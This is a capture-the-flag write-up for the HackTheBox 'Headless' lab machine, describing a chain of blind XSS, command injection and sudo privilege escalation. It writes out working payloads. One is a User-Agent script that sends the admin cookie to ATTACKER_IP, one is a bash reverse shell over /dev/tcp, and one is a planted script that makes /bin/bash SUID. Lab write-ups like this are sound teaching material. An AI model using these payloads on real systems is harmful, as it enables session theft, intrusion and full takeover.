# HTB: Headless

**Difficulty:** Easy
**OS:** Linux
**IP:** 10.129.144.26

## Synopsis

Headless is an easy Linux machine centered on a blind XSS vulnerability
in a customer support form, which is used to hijack an administrator's
session. From the resulting admin dashboard, a command injection
vulnerability in a "report generation" feature grants a shell. Privilege
escalation then comes from a sudo-permitted script that calls another
script via a relative path instead of an absolute one.

## Recon

Nmap showed just two ports: SSH, and a Werkzeug (Flask) dev server on
port 5000 serving a "Under Construction" page. The only real content
was a `/support` customer support form.

## Foothold: Blind XSS via the User-Agent header

Submitting the support form with an obvious XSS payload in the
**message** field didn't execute anything directly, but it did trip a
detection mechanism:

```
Hacking Attempt Detected
Your IP address has been flagged, a report with your browser
information has been sent to the administrators for investigation.
```

That report echoed back the full raw request — method, headers, and
critically, the **User-Agent** string — unsanitized inside a `<pre>`
block:

![Hacking Attempt Detected report, echoing raw request headers including User-Agent and Cookie](./report-screenshot.png) 

That's the actual injection point: whatever this same report looks
like when an admin reviews it internally, the User-Agent field renders
unescaped. So the real payload needs to live in User-Agent, with the
message field just there to trip the "report generated" trigger:

```bash
curl -s -X POST http://10.129.144.26:5000/support \
  -A 'Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0<script>var i=new Image();i.src="http://ATTACKER_IP:8000/?cookie="+btoa(document.cookie);</script>' \
  -d "fname=test&lname=test&email=test@test.com&phone=123456789&message=<script>alert(1)</script>"
```

With a listener running (`python3 -m http.server 8000`), the admin
bot's review of the report fired the payload within a couple of
minutes:

```
GET /?cookie=aXNfYWRtaW49SW1Ga2JXbHVJZy5kbXpEa1pORW02Q0swb3lMMWZiTS1TblhwSDA=
```

Decoding the base64 revealed the admin's real, signed session cookie:

```bash
echo "aXNfYWRtaW49SW1Ga2JXbHVJZy5kbXpEa1pORW02Q0swb3lMMWZiTS1TblhwSDA=" | base64 -d
# is_admin=ImFkbWluIg.dmzDkZNEm6CK0oyL1fbM-SnXpH0
```

The cookie is a Flask `itsdangerous`-signed value — the role portion
(`ImFkbWluIg` → `"admin"`) can't be forged without the server's secret
key, which is exactly why the XSS cookie theft was necessary rather
than just guessing/crafting a cookie directly.

## Admin dashboard → command injection

Using the stolen cookie against `/dashboard` (which previously 500'd
with no cookie, and 401'd with a forged `user`-role cookie) returned a
proper admin panel: a "Generate a website health report" form taking a
`date` parameter.

That field turned out to be directly vulnerable to command injection:

```bash
curl -s -X POST http://10.129.144.26:5000/dashboard \
  --cookie "is_admin=ImFkbWluIg.dmzDkZNEm6CK0oyL1fbM-SnXpH0" \
  -d "date=2023-09-15;id"
```

```
uid=1000(dvir) gid=1000(dvir) groups=1000(dvir),100(users)
```

Confirmed code execution as `dvir`. Escalated to a full reverse shell:

```bash
curl -s -X POST http://10.129.144.26:5000/dashboard \
  --cookie "is_admin=ImFkbWluIg.dmzDkZNEm6CK0oyL1fbM-SnXpH0" \
  --data-urlencode "date=2023-09-15;bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1'"
```

`user.txt` captured.

## Privilege escalation

```bash
sudo -l
```

```
User dvir may run the following commands on headless:
    (ALL) NOPASSWD: /usr/bin/syscheck
```

Reading `/usr/bin/syscheck` showed every command invoked with an
absolute path — except one:

```bash
if ! /usr/bin/pgrep -x "initdb.sh" &>/dev/null; then
  /usr/bin/echo "Database service is not running. Starting it..."
  ./initdb.sh 2>/dev/null
```

`./initdb.sh` is called with a **relative path**, meaning it resolves
against whatever the current working directory is when `syscheck`
runs — and since `sudo` runs it as root, planting a malicious
`initdb.sh` in the working directory before invoking `sudo syscheck`
hands over root execution:

```bash
cd /tmp
cat > initdb.sh << 'EOF'
#!/bin/bash
chmod +s /bin/bash
EOF
chmod +x initdb.sh
sudo /usr/bin/syscheck
/bin/bash -p
```

Root achieved; `root.txt` captured.

## Summary of the chain

1. Support form's message field triggers a "Hacking Attempt Detected" report that embeds raw request headers unsanitized
2. User-Agent header is the actual stored-XSS injection point into that report
3. Blind XSS payload steals the admin's signed `is_admin` session cookie when the report is reviewed
4. Stolen cookie grants access to `/dashboard`, whose report-date field is vulnerable to OS command injection
5. Command injection → reverse shell as `dvir` → `user.txt`
6. `sudo -l` reveals NOPASSWD rights on `/usr/bin/syscheck`, which calls `./initdb.sh` via a relative path
7. Planting a malicious `initdb.sh` in the working directory and running `sudo syscheck` executes it as root → `root.txt`

## Lessons learned

- A "report" or "detected attack" page that echoes back raw request data is itself a prime target — the defensive mechanism became the actual XSS vector.
- Signed session cookies (Flask `itsdangerous`, etc.) can't be forged by guessing the role value; blind XSS to exfiltrate the real cookie is the correct move once a signature scheme is identified.
- A script otherwise written with careful absolute paths is only as safe as its weakest line — one relative-path call undermines the whole hardening effort.
